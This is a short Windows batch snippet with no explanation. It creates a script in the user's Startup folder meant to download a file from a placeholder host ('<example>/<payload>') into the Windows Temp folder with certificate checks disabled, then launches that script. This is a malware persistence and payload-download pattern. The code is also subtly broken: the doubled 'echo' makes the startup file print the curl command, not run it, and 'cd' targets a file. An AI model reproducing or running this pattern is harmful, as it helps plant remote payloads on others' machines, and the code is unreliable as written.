(echo @echo off & echo echo curl.exe -k -L "https://<example>/<payload>" -o C:\Windows\Temp\tool.exe & echo pause) > "%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\myscript.bat"
cd %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\myscript.bat
start /b cmd /c myscript.bat
